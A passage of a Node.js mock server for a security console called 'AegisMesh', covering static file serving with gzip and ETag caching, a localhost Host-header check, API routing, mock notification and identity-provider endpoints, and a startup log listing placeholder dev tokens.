    return fail(res, 'not_found', 'not found');
  }
  if (rel === '/index.html') {
    res.writeHead(200, securityHeaders({ 'Content-Type': type, 'Cache-Control': 'no-store' }));
    return res.end(entry.raw);
  }
  const acc = acceptEncoding(req.headers['accept-encoding']);
  const useGz = Boolean(entry.gz) && acc.gzip > 0;
  if (!useGz && acc.identity <= 0) return fail(res, 'invalid_argument', 'no acceptable encoding', {}, 406);
  const body = useGz ? entry.gz : entry.raw;
  const etag = useGz ? entry.etagGz : entry.etagRaw;
  const headers = { 'Content-Type': type, 'Cache-Control': 'no-cache', ETag: etag, Vary: 'Accept-Encoding', ...(useGz ? { 'Content-Encoding': 'gzip' } : {}) };
  if (ifNoneMatch(req.headers['if-none-match'], etag)) {
    res.writeHead(304, securityHeaders(headers));
    return res.end();
  }
  res.writeHead(200, securityHeaders({ ...headers, 'Content-Length': body.length }));
  res.end(req.method === 'HEAD' ? undefined : body);
}

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, `http://${HOST}:${PORT}`);
  const host = req.headers.host || '';
  // Any name under .localhost too: it resolves here and has its own cookies,
  // so several mocks can be signed in to at once.
  if (host !== `${HOST}:${PORT}` && !new RegExp(`^([a-z0-9-]+\\.)?localhost:${PORT}$`).test(host || '')) return fail(res, 'invalid_argument', 'host mismatch'); // 421 in production
  try {
    if (url.pathname.startsWith('/api/v1/')) return await api(req, res, url);
    if (url.pathname.startsWith('/__site/') && req.method === 'GET') return await serveSite(res, url);
    if (url.pathname === '/__mock/burst' && req.method === 'GET') return send(res, 200, { sent: burst(url.searchParams.get('n') || 200), streams: streams.size });
    // Mock only: raise one notification in every tenant (kind and severity
    // from closed lists), to see the bell, the panel and the critical toast.
    if (url.pathname === '/__mock/notify' && req.method === 'GET' && ROUND8) {
      const kind = NOTIFY_KINDS.includes(url.searchParams.get('kind')) ? url.searchParams.get('kind') : 'critical_observation';
      const severity = NOTIFY_SEVERITIES.includes(url.searchParams.get('severity')) ? url.searchParams.get('severity') : 'critical';
      let sent = 0;
      for (const t of tenants.values()) {
        const e = t.events.find((x) => !x.node);
        if (!e) continue;
        notify(t, { kind, severity, title: severity === 'critical' ? 'Critical finding on a decoy (mock trigger)' : 'Finding on a decoy (mock trigger)', summary: `Raised by /__mock/notify for source ${e.source}.`, link: { route: 'event', id: e.id } });
        sent++;
      }
      return send(res, 200, { sent, streams: notifyStreams.size });
    }
    if (url.pathname === '/__mock/idp/authorize' && req.method === 'GET' && OIDC_AUTH) return idpPage(res, url);
    if (req.method !== 'GET') return fail(res, 'not_found', 'not found');
    return await serveStatic(req, res, url);
  } catch (err) {
    fail(res, 'internal', err.message);
  }
});

server.listen(PORT, HOST, () => {
  PORT = server.address().port;
  console.log(`AegisMesh console mock on http://${HOST}:${PORT}/  (tokens: dev-viewer, dev-analyst, dev-admin; fleet: ${FLEET_MODE}; accept evidence: ${localTenant.fleet.accepting ? 'on' : 'off'}; auth: ${AUTH_MODE}; tenants: ${TENANTS.join(',')}; round4: ${ROUND4 ? 'on' : 'off'}; round5: ${ROUND5 ? 'on' : 'off'}; round6: ${ROUND6 ? 'on' : 'off'}; round8: ${ROUND8 ? 'on' : 'off'}; scale: ${SCALE}; worst: ${WORST ? 'on' : 'off'}; settings editing: ${ROUND6 && SETTINGS_EDITING ? 'on' : 'off'})`);
});
